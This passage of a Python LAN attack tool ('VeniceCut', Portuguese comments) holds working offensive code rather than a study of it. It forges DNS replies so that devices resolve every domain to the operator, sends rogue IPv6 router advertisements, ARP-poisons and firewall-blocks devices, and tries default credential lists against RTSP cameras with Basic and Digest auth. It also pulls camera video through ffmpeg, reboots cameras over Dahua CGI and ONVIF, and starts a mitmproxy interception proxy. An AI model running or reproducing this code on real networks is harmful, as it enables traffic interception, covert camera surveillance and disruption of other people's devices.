            except Exception:
                pass
            for _ in range(8):
                if not self.portal_on or self.stop:
                    break
                time.sleep(1)

    def portal_desligar(self):
        self.portal_on = False
        if self.portal_http:
            try:
                self.portal_http.shutdown()
                self.portal_http.server_close()
            except Exception:
                pass
            self.portal_http = None
        self._portal_fw(False)
        with self.lock:
            capturados = list(self._portal_capturados)
            self._portal_capturados.clear()
            self._portal_liberados.clear()
        for ip in capturados:
            with self.lock:
                d = self.devices.get(ip)
                ainda = bool(d) and d.state == "spy"
            if ainda:
                self.despioar(ip)
        self.diag("portal desligado", "portal")

    def _portal_dns(self, p, src, nome):
        # Antes so forjava resposta para os dominios de sonda de captive
        # portal (PROBES_PORTAL) - os que Android/iOS/Windows consultam
        # UMA UNICA VEZ, ao entrar na rede, pra decidir se mostra tela de
        # login. Um aparelho que ja estava conectado ha minutos (a TV do
        # log) nunca refaz essa sonda, entao nenhum dominio REAL que ela
        # pedia batia em PROBES_PORTAL: a resolucao de DNS dela seguia
        # 100% normal e ela falava direto com o site de verdade - exatamente
        # o que o log mostrava (conexao direta a google/cloudflare logo
        # apos "portal ligado", nenhuma linha "forjado" pra ela). Agora,
        # enquanto o portal esta ligado e o aparelho esta "em tratamento"
        # (nao "ok"), QUALQUER dominio que ela perguntar volta apontando
        # pra nos - so assim um aparelho ja online e forcado a tentar nos
        # alcancar. (_relay() complementa isso: enquanto o portal estiver
        # ligado, so deixa passar porta 80/53 pra quem esta "em tratamento",
        # senao o aparelho conseguiria completar a conexao real por outra
        # porta antes mesmo de precisar do DNS forjado.)
        if not self.portal_on or not self.portal_url:
            return False
        if UDP not in p or p[UDP].dport != 53:
            return False  # porta 5353 (mDNS) fica de fora, so DNS unicast normal
        with self.lock:
            d = self.devices.get(src)
        if not d or d.state == "ok":
            return False
        alvo = self._mac_alvo(d) or BRD
        try:
            tipo = p[DNS].qd.qtype
        except Exception:
            tipo = 1
        if tipo == 28:
            resp = (Ether(dst=alvo, src=self.my_mac) / IP(src=p[IP].dst, dst=src) /
                    UDP(sport=53, dport=p[UDP].sport) /
                    DNS(id=p[DNS].id, qr=1, aa=1, qd=p[DNS].qd))
        else:
            resp = (Ether(dst=alvo, src=self.my_mac) / IP(src=p[IP].dst, dst=src) /
                    UDP(sport=53, dport=p[UDP].sport) /
                    DNS(id=p[DNS].id, qr=1, aa=1, qd=p[DNS].qd,
                        an=DNSRR(rrname=p[DNS].qd.qname, type="A", ttl=30,
                                 rdata=self.my_ip)))
        self._sendp(resp)
        self.diag(f"portal: {nome} forjado para {self.my_ip}", "portal")
        return True

    # ---- RA IPv6
    def ra_ligar(self, ligar):
        self.ra_ativo = ligar
        if ligar and not (self._ra_th and self._ra_th.is_alive()):
            self._ra_th = threading.Thread(target=self._ra_loop, daemon=True)
            self._ra_th.start()
            self.add_log("RA IPv6 ligado (SLAAC apontando para voce)")
        elif not ligar:
            self.add_log("RA IPv6 desligado")

    def _ra_loop(self):
        ll = link_local(self.my_mac)
        while self.ra_ativo and not self.stop:
            try:
                pkt = (Ether(dst=MC6, src=self.my_mac) /
                       IPv6(src=ll, dst="ff02::1", hlim=255) /
                       ICMPv6ND_RA(chlim=255, routerlifetime=1800) /
                       ICMPv6NDOptSrcLLAddr(lladdr=self.my_mac) /
                       ICMPv6NDOptPrefixInfo(prefixlen=64, prefix="fd00:1::",
                                             validlifetime=3600,
                                             preferredlifetime=1800, L=1, A=1))
                self._sendp(pkt)
            except Exception:
                pass
            time.sleep(5)

    # ---- vigia de IP novo
    def _vigia_loop(self):
        # Observa TODO aparelho ja conhecido (nao so os em tratamento): se o
        # MAC reaparecer com outro IP no cache ARP do sistema (lease novo de
        # DHCP, tipico de iPhone/Android com MAC privado por rede), muda a
        # linha de lugar em vez de deixar o scan() criar um aparelho novo.
        while not self.stop:
            time.sleep(5)
            try:
                with self.lock:
                    por_mac = {}
                    for d in self.devices.values():
                        m = self._mac_alvo(d)
                        if m:
                            por_mac.setdefault(m, d)
                if not por_mac:
                    continue
                r = run(["arp", "-a"], 8)
                for ln in (r.stdout or "").splitlines():
                    m = re.search(r"(\d+\.\d+\.\d+\.\d+)\s+([0-9a-fA-F-]{17})", ln)
                    if not m:
                        continue
                    ip = m.group(1)
                    mac = norm(m.group(2))
                    if ip in self.devices or ip in (self.my_ip, self.gw_ip):
                        continue
                    d = por_mac.get(mac)
                    if not d or d.ip == ip:
                        continue
                    self._adotar(ip, mac, d)
            except Exception as e:
                self._erro("vigia", f"vigia: erro {e}")

    def _adotar(self, ip_novo, mac, d):
        # Mesmo MAC ja rastreado sob outro IP: move a linha existente para
        # o IP novo em vez de duplicar o aparelho (mantem historico/estado).
        ip_velho, estado = d.ip, d.state
        with self.lock:
            if ip_novo in self.devices or ip_velho not in self.devices:
                return
            self.devices.pop(ip_velho, None)
            d.ip = ip_novo
            self.devices[ip_novo] = d
        self._ip_mudou(ip_velho, ip_novo, mac, estado)

    # ---- varredura
    def scan(self, cidr):
        if self.scanning:
            return
        self.scanning = True
        try:
            rede = ipaddress.ip_network(cidr, strict=False)
            if rede.num_addresses > 1024:
                # prefixo() devolve qualquer coisa entre /8 e /32 como
                # "valido" - numa rede de verdade com prefixo incomum
                # (certas VPNs/redes corporativas) isso vira uma lista de
                # milhoes de IPs, trava alocando a lista e tentando abrir
                # uma thread de ping pra cada lote. Limita pra /24 em volta
                # do nosso proprio IP, que cobre qualquer rede domestica.
                rede_antes = rede
                rede = ipaddress.ip_network(f"{self.my_ip}/24", strict=False)
                self.add_log(f"rede {rede_antes} grande demais pra varrer "
                             f"inteira ({rede_antes.num_addresses} enderecos), "
                             f"limitando a {rede}")
            alvos = [str(h) for h in rede.hosts()]
        except Exception:
            self.scanning = False
            return
        self.add_log(f"varrendo {cidr}")

        def pingar(ip):
            run(["ping", "-n" if IS_WIN else "-c", "1", "-w" if IS_WIN else "-W",
                 "400" if IS_WIN else "1", ip], 3)

        for i in range(0, len(alvos), 32):
            lote = alvos[i:i + 32]
            threading.Thread(target=lambda l=lote: [pingar(x) for x in l],
                             daemon=True).start()
        time.sleep(0.7)
        # pdst=str(rede), nao cidr: o scapy expande uma string de rede em
        # ARP(pdst=...) pra 1 pacote por endereco - com o cidr original (sem
        # o limite acima) isso mandaria um ARP pra cada IP de uma /8 inteira
        # de uma vez.
        sendp(Ether(dst=BRD) / ARP(pdst=str(rede)), iface=self.iface, verbose=0)

        achados = {}
        try:
            for p in sniff(iface=self.iface, filter="arp", timeout=2.0, store=True):
                if ARP in p and p[ARP].op == 2:
                    ip = p[ARP].psrc
                    try:
                        if ipaddress.ip_address(ip) in rede:
                            achados[ip] = norm(p[ARP].hwsrc)
                    except Exception:
                        pass
        except Exception:
            pass

        r = run(["arp", "-a"])
        if r and r.stdout:
            for ln in r.stdout.splitlines():
                m = re.search(r"(\d+\.\d+\.\d+\.\d+)\s+([0-9a-fA-F-]{17})", ln)
                if m:
                    try:
                        if ipaddress.ip_address(m.group(1)) in rede:
                            achados[m.group(1)] = norm(m.group(2))
                    except Exception:
                        pass

        self.diag(f"varredura {cidr}: {len(achados)} resposta(s) "
                  f"{sorted(achados.items())}", "scan")

        novos = 0
        sujos = 0
        movidos = []
        with self.lock:
            for ip, mac in achados.items():
                if not mac_valido(mac) or ip in (self.my_ip, self.gw_ip):
                    continue
                if ip in (str(rede.broadcast_address), str(rede.network_address)):
                    continue
                confiavel = mac not in (self.my_mac, FAKE_MAC)
                d = self.devices.get(ip)
                if d:
                    if confiavel and d.mac != mac:
                        d.mac = mac
                        d.vendor = vendor(mac)
                    elif not confiavel and d.mac in (self.my_mac, FAKE_MAC):
                        sujos += 1
                    continue
                if not confiavel:
                    self.devices[ip] = Device(ip=ip, mac=mac, vendor=vendor(mac))
                    sujos += 1
                    novos += 1
                    continue
                # Mesmo MAC ja rastreado sob outro IP (ex.: iPhone/Android
                # pegou lease novo do DHCP, mas o MAC privado por rede nao
                # mudou): move a linha existente para o IP novo em vez de
                # criar um aparelho duplicado - preserva historico, estado
                # (espiando/limitado/bloqueado/etc) e evita a lista encher
                # de linhas repetidas do mesmo aparelho fisico.
                existente = next((o for o in self.devices.values()
                                  if o.mac == mac), None)
                if existente:
                    ip_velho, estado = existente.ip, existente.state
                    if ip_velho != ip and ip not in self.devices:
                        self.devices.pop(ip_velho, None)
                        existente.ip = ip
                        self.devices[ip] = existente
                        movidos.append((ip_velho, ip, mac, estado))
                    continue
                self.devices[ip] = Device(ip=ip, mac=mac, vendor=vendor(mac))
                novos += 1
        if novos:
            self.add_log(f"{novos} aparelho(s) novo(s)")
        if sujos:
            self.add_log(f"{sujos} com MAC do proprio PC (veneno na cache)")
        for ip_velho, ip_novo, mac, estado in movidos:
            self._ip_mudou(ip_velho, ip_novo, mac, estado)
        threading.Thread(target=self._finger_todos, daemon=True).start()
        self.scanning = False

    def _ip_mudou(self, ip_velho, ip_novo, mac, estado):
        # Chamado FORA do lock (faz I/O: netsh/ARP): restaura o veneno no IP
        # antigo, que nao esta mais em uso, e reaplica o tratamento no IP
        # novo quando o aparelho nao estava "ok".
        self.add_log(f"{ip_velho} -> {ip_novo}: mesmo aparelho (MAC {mac}), "
                     f"mantendo historico e estado '{estado}'")
        self.diag(f"ip mudou: {ip_velho} -> {ip_novo} mac={mac} estado={estado}",
                  "vigia")
        if estado == "ok":
            return
        self._restore(ip_velho, mac, 3)
        if estado in ("blocked", "cut", "kicked"):
            if self.fw_block(ip_novo):
                with self.lock:
                    self.bloqueados_fw.add(ip_novo)
            if self.modo_forte:
                self.fw_forte(ip_novo, True)
            self._poison(ip_novo, mac, FAKE_MAC)
            self._poison6(mac, FAKE_MAC)
        else:
            self._poison(ip_novo, mac, self.my_mac)
        self._garantir_sniffer()
        self._ajustar_forwarding()

    def _finger_todos(self):
        with self.lock:
            alvos = [d for d in self.devices.values()
                     if not d.hostname or not d.modelo]
        for d in alvos[:40]:
            self._finger(d)

    def _finger(self, d):
        try:
            mac = self._mac_alvo(d)
            if not d.vendor and mac:
                d.vendor = self._oui_online(mac)
            if not d.hostname:
                d.hostname = (reverse_dns(d.ip) or netbios(d.ip)
                              or mdns_nome(d.ip, mac or None))
            if not d.ports:
                d.ports = portas(d.ip)
            if not d.modelo:
                # antes so tentava UPnP "if not d.ua" - ou seja, se o
                # aparelho mandou QUALQUER User-Agent HTTP (mesmo um que
                # modelo_por_ua() nao reconhece), UPnP/SNMP nunca eram
                # tentados e o modelo ficava vazio pra sempre. Tenta todos
                # os metodos sempre que ainda nao tem modelo.
                nome, mod = upnp_desc(d.ip)
                if nome and not d.apelido:
                    d.apelido = nome
                if mod:
                    d.modelo = mod
                if not d.modelo:
                    descr = snmp_sysdescr(d.ip, mac or None)
                    if descr:
                        d.modelo = descr
                if not d.modelo or not d.apelido:
                    info_m = tv_control.mdns_info(d.ip, mac or None)
                    if info_m.get("modelo") and not d.modelo:
                        d.modelo = info_m["modelo"]
                    if info_m.get("nome") and not d.apelido:
                        d.apelido = info_m["nome"]
            self.diag(f"finger {d.ip}: vendor={d.vendor} host={d.hostname} "
                      f"modelo={d.modelo} portas={d.ports}", "finger")
        except Exception:
            pass

    def tv_detectar(self, ip):
        # Chamado pelo botao "Detectar" da aba TV/Cast - tenta, nessa
        # ordem, Roku ECP (porta 8060, sem login), depois protocolo DIAL
        # (Chromecast e varias Smart TVs - SSDP+REST), depois mDNS puro
        # (so pra pegar nome/modelo quando nao da pra controlar). Guarda
        # em self.tv_cache qual protocolo funcionou, pra tv_tecla/
        # tv_abrir_app/tv_youtube saberem como falar com esse IP depois.
        with self.lock:
            d = self.devices.get(ip)
            mac = self._mac_alvo(d) if d else None
        info = tv_control.roku_info(ip)
        if info.get("modelo") or info.get("nome"):
            info["tipo"] = "roku"
            info["apps"] = tv_control.roku_apps(ip)
            self._tv_aplicar(ip, info)
            self.add_log(f"TV Roku em {ip}: {info.get('modelo') or info.get('nome')}")
            return info
        dial = tv_control.dial_descobrir(ip)
        if dial.get("apps_url"):
            dial["tipo"] = "dial"
            dial["apps"] = []
            self._tv_aplicar(ip, dial)
            self.add_log(f"TV/Cast (DIAL) em {ip}: "
                        f"{dial.get('modelo') or dial.get('nome') or '?'}")
            return dial
        mdns = tv_control.mdns_info(ip, mac)
        if mdns.get("modelo") or mdns.get("nome"):
            mdns["tipo"] = "mdns"
            mdns["apps"] = []
            self._tv_aplicar(ip, mdns)
            self.add_log(f"aparelho em {ip} respondeu mDNS mas nao e "
                        f"controlavel (sem Roku/DIAL): {mdns.get('modelo') or mdns.get('nome')}")
            return mdns
        self.add_log(f"nada de TV/Cast encontrado em {ip} "
                     f"(aparelho desligado ou sem suporte a Roku/DIAL/mDNS)")
        return None

    def _tv_aplicar(self, ip, info):
        with self.lock:
            d = self.devices.get(ip)
            if d:
                if info.get("modelo"):
                    d.modelo = info["modelo"]
                if info.get("nome") and not d.apelido:
                    d.apelido = info["nome"]
            self.tv_cache[ip] = info

    def tv_tecla(self, ip, tecla):
        with self.lock:
            info = self.tv_cache.get(ip, {})
        tipo = info.get("tipo")
        if not tipo:
            self.add_log(f"{ip} nao foi detectado ainda - clique em Detectar primeiro")
            return
        if tipo != "roku":
            # Antes dizia "nao e um Roku detectado" mesmo quando o
            # aparelho TINHA sido detectado (so que como "dial" ou
            # "mdns") - mensagem enganosa que fazia parecer que o
            # Detectar nao tinha funcionado. Tecla de controle remoto
            # avulsa (seta/volume/etc) e coisa do protocolo Roku ECP;
            # DIAL (Chromecast e varias Android TV) so tem "abrir
            # app"/"YouTube", nao tem API de tecla generica - isso nao
            # e bug, e limitacao real do protocolo do aparelho.
            self.add_log(f"{ip} foi detectado como '{tipo}', nao Roku - "
                        f"esse protocolo nao tem tecla de controle remoto "
                        f"avulsa (so Abrir app/YouTube)")
            return
        ok, motivo = tv_control.roku_tecla(ip, tecla)
        self.diag(f"tv tecla {tecla} -> {ip} ok={ok} motivo={motivo}", "tv")
        if not ok:
            self.add_log(f"tecla {tecla} falhou em {ip}: {motivo}")

    def tv_abrir_app(self, ip, app_id):
        with self.lock:
            info = self.tv_cache.get(ip, {})
        tipo = info.get("tipo")
        if not tipo:
            self.add_log(f"{ip} nao foi detectado ainda - clique em Detectar primeiro")
            return
        if tipo != "roku":
            self.add_log(f"{ip} foi detectado como '{tipo}', nao Roku - "
                        f"abrir app por id so funciona em Roku (em DIAL, use "
                        f"o botao Abrir YouTube)")
            return
        ok, motivo = tv_control.roku_abrir_app(ip, app_id)
        self.diag(f"tv abrir_app {app_id} -> {ip} ok={ok} motivo={motivo}", "tv")
        self.add_log(f"abrir app {app_id} em {ip}: "
                    f"{'ok' if ok else 'falhou: ' + motivo}")

    def tv_youtube(self, ip):
        with self.lock:
            info = self.tv_cache.get(ip, {})
        tipo = info.get("tipo")
        if tipo == "roku":
            ok, motivo = tv_control.roku_abrir_app(ip, "837")
        elif tipo == "dial":
            ok, motivo = tv_control.dial_lancar_youtube(info.get("apps_url", ""))
        else:
            dial = tv_control.dial_descobrir(ip)
            if dial.get("apps_url"):
                ok, motivo = tv_control.dial_lancar_youtube(dial["apps_url"])
            else:
                ok, motivo = False, "aparelho nao detectado - clique em Detectar primeiro"
        self.diag(f"tv youtube -> {ip} tipo={tipo} ok={ok} motivo={motivo}", "tv")
        self.add_log(f"abrir YouTube em {ip}: {'ok' if ok else 'falhou: ' + motivo}")

    def _oui_online(self, mac):
        chave = norm(mac)[:8]
        with self.lock:
            if chave in self._oui_cache:
                return self._oui_cache[chave]
        nome = ""
        try:
            import urllib.request
            req = urllib.request.Request(f"https://api.macvendors.com/{chave}",
                                         headers={"User-Agent": "VeniceCut"})
            with urllib.request.urlopen(req, timeout=4) as r:
                nome = r.read().decode("latin-1").strip()[:30]
        except Exception:
            pass
        with self.lock:
            self._oui_cache[chave] = nome
        return nome

    # ---- cameras
    @staticmethod
    def _probe_rtsp(ip):
        try:
            with socket.socket() as s:
                s.settimeout(0.45)
                if s.connect_ex((ip, 554)) != 0:
                    return None
            with socket.socket() as s:
                s.settimeout(1.0)
                s.connect((ip, 554))
                s.send(b"OPTIONS rtsp://%s/ RTSP/1.0\r\nCSeq: 1\r\n\r\n" % ip.encode())
                r = s.recv(200)
            if b"RTSP" in r or b"Public:" in r:
                return ip
        except Exception:
            pass
        return None

    def descobrir_cameras(self, cidr=None):
        achados = {}

        def ws():
            try:
                probe = (b'<?xml version="1.0"?><e:Envelope '
                         b'xmlns:e="http://www.w3.org/2003/05/soap-envelope" '
                         b'xmlns:w="http://schemas.xmlsoap.org/ws/2004/08/addressing" '
                         b'xmlns:d="http://schemas.xmlsoap.org/ws/2005/04/discovery" '
                         b'xmlns:dn="http://www.onvif.org/ver10/network/wsdl">'
                         b'<e:Header><w:MessageID>uuid:1</w:MessageID>'
                         b'<w:To>urn:schemas-xmlsoap-org:ws:2005:04:discovery</w:To>'
                         b'<w:Action>http://schemas.xmlsoap.org/ws/2005/04/discovery/Probe</w:Action>'
                         b'</e:Header><e:Body><d:Probe><d:Types>dn:NetworkVideoTransmitter'
                         b'</d:Types></d:Probe></e:Body></e:Envelope>')
                sendp(Ether(dst="01:00:5e:7f:ff:fa") / IP(dst="239.255.255.250", ttl=4) /
                      UDP(sport=3702, dport=3702) / Raw(probe), iface=self.iface, verbose=0)
                sendp(Ether(dst="01:00:5e:7f:ff:fa") / IP(dst="239.255.255.250", ttl=4) /
                      UDP(sport=1900, dport=1900) /
                      Raw(b"M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\n"
                          b'MAN: "ssdp:discover"\r\nMX: 2\r\nST: ssdp:all\r\n\r\n'),
                      iface=self.iface, verbose=0)
                for p in sniff(iface=self.iface, filter="udp port 3702 or udp port 1900",
                               timeout=2.5, store=True):
                    try:
                        txt = bytes(p[Raw].load).decode("latin-1", "ignore")
                        m = re.search(r"(?:XAddrs>|LOCATION:\s*)(http://[^\s<]+)", txt, re.I)
                        achados[p[IP].src] = m.group(1) if m else ""
                    except Exception:
                        pass
            except Exception:
                pass

        t_ws = threading.Thread(target=ws, daemon=True)
        t_ws.start()

        if cidr:
            try:
                ips = [str(h) for h in ipaddress.ip_network(cidr, strict=False).hosts()]
            except Exception:
                ips = []
            with ThreadPoolExecutor(max_workers=64) as ex:
                for r in ex.map(self._probe_rtsp, ips):
                    if r:
                        achados.setdefault(r, f"rtsp://{r}:554")

        # Espera a thread ws() (ONVIF/SSDP, ate 2.5s) terminar antes de
        # devolver o dict: sem isto, quando a varredura RTSP acima terminava
        # mais rapido, o chamador (_cams na GUI) podia ficar iterando
        # achados.items() enquanto ws() ainda escrevia nele - risco real de
        # RuntimeError (dict changed size during iteration) e de perder
        # cameras achadas por ONVIF/SSDP depois do retorno.
        t_ws.join(timeout=3)

        with self.lock:
            for ip, d in self.devices.items():
                if 554 in (d.ports or []):
                    achados.setdefault(ip, f"rtsp://{ip}:554")
        self.diag(f"cameras encontradas: {achados}", "cam")
        return achados

    def _rtsp_esquema(self, ip, caminho):
        # 1 DESCRIBE sem credencial so pra descobrir se o servidor pede
        # Basic ou Digest (e pegar realm/nonce do Digest) - o esquema nao
        # depende de qual credencial vai ser testada depois, so manda uma
        # vez por caminho em vez de uma vez por combinacao credencial x
        # caminho (antes so tentava Basic, entao qualquer camera que exige
        # Digest - Hikvision e varios clones, bem comum - nunca autenticava
        # com NENHUMA credencial da lista, mesmo com a senha certa nela).
        try:
            with socket.socket() as sk:
                sk.settimeout(1.2)
                sk.connect((ip, 554))
                sk.send(f"DESCRIBE rtsp://{ip}:554{caminho} RTSP/1.0\r\n"
                       f"CSeq: 1\r\n\r\n".encode())
                r = sk.recv(1200).decode("latin-1", "ignore")
        except Exception:
            return None
        if "RTSP/1.0 200" in r:
            return "nenhum", {}
        m = re.search(r"WWW-Authenticate:\s*Digest\s+(.+)", r, re.I)
        if m:
            return "digest", dict(re.findall(r'(\w+)="([^"]*)"', m.group(1)))
        if re.search(r"WWW-Authenticate:\s*Basic", r, re.I):
            return "basic", {}
        return None

    def _rtsp_tentar(self, ip, caminho, u, s, esquema, campos):
        uri = f"rtsp://{ip}:554{caminho}"
        if esquema == "digest":
            realm, nonce = campos.get("realm", ""), campos.get("nonce", "")
            qop = campos.get("qop", "")
            ha1 = hashlib.md5(f"{u}:{realm}:{s}".encode()).hexdigest()
            ha2 = hashlib.md5(f"DESCRIBE:{uri}".encode()).hexdigest()
            if "auth" in qop.split(","):
                # servidor exige qop=auth - resposta tem que incluir
                # nc/cnonce/qop no hash, senao o servidor rejeita mesmo com
                # a senha certa (formula diferente da sem qop).
                nc, cnonce = "00000001", hashlib.md5(os.urandom(8)).hexdigest()[:16]
                resp = hashlib.md5(
                    f"{ha1}:{nonce}:{nc}:{cnonce}:auth:{ha2}".encode()).hexdigest()
                auth = (f'Digest username="{u}", realm="{realm}", nonce="{nonce}", '
                       f'uri="{uri}", response="{resp}", qop=auth, nc={nc}, '
                       f'cnonce="{cnonce}"')
            else:
                resp = hashlib.md5(f"{ha1}:{nonce}:{ha2}".encode()).hexdigest()
                auth = (f'Digest username="{u}", realm="{realm}", nonce="{nonce}", '
                       f'uri="{uri}", response="{resp}"')
        else:
            cab = base64.b64encode(f"{u}:{s}".encode()).decode()
            auth = f"Basic {cab}"
        try:
            with socket.socket() as sk:
                sk.settimeout(1.2)
                sk.connect((ip, 554))
                sk.send(f"DESCRIBE {uri} RTSP/1.0\r\nCSeq: 2\r\n"
                       f"Authorization: {auth}\r\n\r\n".encode())
                r = sk.recv(600)
            return b"RTSP/1.0 200" in r
        except Exception:
            return False

    def testar_credencial(self, ip):
        for caminho in CAMINHOS_CAM:
            info = self._rtsp_esquema(ip, caminho)
            if not info:
                continue
            esquema, campos = info
            if esquema == "nenhum":
                return "", "", caminho
            for u, s in CREDS_CAM:
                if self._rtsp_tentar(ip, caminho, u, s, esquema, campos):
                    return u, s, caminho
        return None

    def abrir_stream(self, ip, cb):
        self.fechar_stream(ip)
        if not shutil.which("ffmpeg"):
            self.add_log("ffmpeg nao encontrado no PATH")
            return False
        cred = self.testar_credencial(ip)
        if not cred:
            self.add_log(f"sem credencial valida em {ip} (testei as padrao)")
            return False
        u, s, caminho = cred
        # testar_credencial() pode devolver ("", "", caminho) quando a
        # camera nao pede autenticacao nenhuma - nesse caso NAO bota
        # "user:senha@" na URL (ffmpeg/RTSP trata ":@" como credencial
        # vazia de verdade, nem toda camera aceita isso de forma limpa).
        url = (f"rtsp://{u}:{s}@{ip}:554{caminho}" if u or s
              else f"rtsp://{ip}:554{caminho}")
        self.add_log(f"abrindo {ip} com {(u + ':' + s) if (u or s) else 'sem credencial'} "
                    f"em {caminho}")
        parar = threading.Event()
        processo = {}
        self.cam_streams[ip] = (parar, processo)

        def laco():
            import io
            try:
                pr = subprocess.Popen(
                    ["ffmpeg", "-loglevel", "error", "-rtsp_transport", "tcp",
                     "-i", url, "-f", "image2pipe", "-vcodec", "mjpeg",
                     "-q:v", "5", "-vf", "scale=352:-1", "-r", "5", "pipe:1"],
                    stdout=subprocess.PIPE, stderr=subprocess.DEVNULL,
                    creationflags=CNW)
            except Exception as e:
                self.add_log(f"ffmpeg falhou: {e}")
                return
            processo["pr"] = pr
            buf = b""
            while not parar.is_set() and pr.poll() is None:
                pedaco = pr.stdout.read(16384)
                if not pedaco:
                    break
                buf += pedaco
                while True:
                    ini = buf.find(b"\xff\xd8")
                    if ini < 0:
                        buf = buf[-2:]
                        break
                    fim = buf.find(b"\xff\xd9", ini + 2)
                    if fim < 0:
                        buf = buf[ini:]
                        break
                    jpg = buf[ini:fim + 2]
                    buf = buf[fim + 2:]
                    try:
                        cb(Image.open(io.BytesIO(jpg)).convert("RGB"))
                    except Exception:
                        pass
            try:
                pr.kill()
            except Exception:
                pass
            self.add_log(f"stream {ip} encerrado")

        threading.Thread(target=laco, daemon=True).start()
        return True

    def fechar_stream(self, ip):
        # parar.set() sozinho nao adianta se a thread estiver parada num
        # pr.stdout.read() bloqueante (camera travada/muda): sem dar kill no
        # ffmpeg direto, a thread (e o processo) ficava pendurada ate a
        # camera mandar mais dados - inclusive no fechamento do programa
        # inteiro, que chama fechar_stream() pra cada camera aberta.
        item = self.cam_streams.pop(ip, None)
        if not item:
            return
        parar, processo = item
        parar.set()
        pr = processo.get("pr")
        if pr:
            try:
                pr.kill()
            except Exception:
                pass

    def _onvif_reboot(self, ip, u, s):
        # Fallback generico pra qualquer camera ONVIF (Hikvision, Axis,
        # clones chineses, etc.) - magicBox.cgi so existe em Dahua/
        # Intelbras. SystemReboot e operacao padrao ONVIF, autenticada por
        # WS-Security UsernameToken com PasswordDigest (SHA1 de
        # nonce+created+senha), nao HTTP Basic/Digest.
        nonce = os.urandom(16)
        criado = datetime.utcnow().strftime("%Y-%m-%dT%H:%M:%SZ")
        digest = base64.b64encode(
            hashlib.sha1(nonce + criado.encode() + s.encode()).digest()).decode()
        nonce_b64 = base64.b64encode(nonce).decode()
        corpo = (
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope" '
            'xmlns:tds="http://www.onvif.org/ver10/device/wsdl">'
            '<soap:Header><wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/'
            '2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd" '
            'xmlns:wsu="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-'
            'wssecurity-utility-1.0.xsd"><wsse:UsernameToken>'
            f"<wsse:Username>{html.escape(u)}</wsse:Username>"
            '<wsse:Password Type="http://docs.oasis-open.org/wss/2004/01/'
            f'oasis-200401-wss-username-token-profile-1.0#PasswordDigest">{digest}'
            "</wsse:Password>"
            '<wsse:Nonce EncodingType="http://docs.oasis-open.org/wss/2004/01/'
            f'oasis-200401-wss-soap-message-security-1.0#Base64Binary">{nonce_b64}'
            "</wsse:Nonce>"
            f"<wsu:Created>{criado}</wsu:Created>"
            "</wsse:UsernameToken></wsse:Security></soap:Header>"
            "<soap:Body><tds:SystemReboot/></soap:Body></soap:Envelope>"
        ).encode("utf-8")
        import urllib.request
        for caminho in ("/onvif/device_service", "/onvif/device",
                        "/onvif/devicemgmt.asmx"):
            try:
                req = urllib.request.Request(
                    f"http://{ip}{caminho}", data=corpo, method="POST",
                    headers={"Content-Type": 'application/soap+xml; charset=utf-8'})
                with urllib.request.urlopen(req, timeout=6) as r:
                    r.read(2000)
                return True
            except Exception:
                continue
        return False

    def reboot_camera(self, ip):
        cred = self.testar_credencial(ip)
        if not cred:
            return False
        u, s, _ = cred
        for acao in ("reboot", "rebootSystem"):
            alvo = f"http://{ip}/cgi-bin/magicBox.cgi?action={acao}"
            r = run(["curl", "-s", "-m", "6", "--digest",
                     "-u", f"{u}:{s}", alvo], 10)
            if r and "OK" in (r.stdout or ""):
                self.add_log(f"reboot enviado para {ip} (Dahua/Intelbras)")
                return True
        if self._onvif_reboot(ip, u, s):
            self.add_log(f"reboot enviado para {ip} (ONVIF generico)")
            return True
        return False

    # ---- proxy
    def pasta_certificado(self):
        return os.path.join(os.path.expanduser("~"), ".mitmproxy")

    def _mitmdump(self):
        exe = shutil.which("mitmdump")
        if exe:
            return exe
        pastas = [sysconfig.get_path("scripts") or "",
                  os.path.join(os.path.dirname(sys.executable), "Scripts"),
                  os.path.join(os.path.expanduser("~"), "AppData", "Roaming",
                               "Python", "Python%d%d" % sys.version_info[:2], "Scripts"),
                  os.path.join(os.path.expanduser("~"), ".local", "bin"),
                  "/usr/local/bin", "/usr/bin"]
        for pasta in pastas:
            for nome in ("mitmdump.exe", "mitmdump"):
                caminho = os.path.join(pasta, nome)
                if os.path.exists(caminho):
                    return caminho
        return None

    def matar_mitm(self):
        if IS_WIN:
            run(["taskkill", "/F", "/IM", "mitmdump.exe"], 10)
        if self.proxy_proc:
            try:
                self.proxy_proc.kill()
            except Exception:
                pass
            self.proxy_proc = None
        self.proxy_active = False
        self.add_log("mitmdump encerrado a forca")

    def start_proxy(self):
        if self.proxy_active:
            return True
        if not os.path.exists(ADDON):
            self.add_log(f"falta o arquivo {ADDON}")
            return False
        porta = porta_livre(8080)
        if not porta:
            self.add_log("nenhuma porta livre entre 8080 e 8120")
            return False
        self.proxy_porta = porta
        self.diag(f"proxy: porta livre escolhida {porta}", "proxy")
        exe = self._mitmdump()
        if exe:
            cmd = [exe, "-q", "-p", str(porta), "--set", "mode=regular", "-s", ADDON]
        else:
            if not MITM_OK:
                self.add_log("mitmproxy nao instalado. Use o botao Instalar mitmproxy.")
                return False
            cmd = [sys.executable, "-c",
                   "from mitmproxy.tools.main import mitmdump; mitmdump()",
                   "-q", "-p", str(porta), "--set", "mode=regular", "-s", ADDON]
            self.add_log("mitmdump fora do PATH, subindo pelo modulo Python.")
        try:
            open(URLS, "w").close()
        except Exception:
            pass
        env = dict(os.environ, VC_URLS=URLS)
        try:
            self.proxy_proc = subprocess.Popen(
                cmd, env=env, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                creationflags=CNW)
        except Exception as e:
            self.add_log(f"proxy nao subiu: {e}")
            self.diag(f"proxy: falha ao subir {e}", "proxy")
            return False
        time.sleep(2.0)
        if self.proxy_proc.poll() is not None:
            self.add_log("proxy morreu logo apos subir")
            self.diag("proxy: morreu logo apos subir", "proxy")
            self.proxy_proc = None
            return False
        self.proxy_active = True
        self.add_log(f"proxy ligado em 0.0.0.0:{porta}")
        self.diag(f"proxy: ligado na porta {porta}", "proxy")
        threading.Thread(target=self._tail_proxy, daemon=True).start()
        return True

    def _tail_proxy(self):
        pos = 0
        while self.proxy_active and not self.stop:
            try:
                if os.path.exists(URLS):
                    with open(URLS, "r", encoding="utf-8") as f:
                        f.seek(pos)
                        for ln in f:
                            ln = ln.strip()
                            if not ln:
                                continue
                            try:
                                o = json.loads(ln)
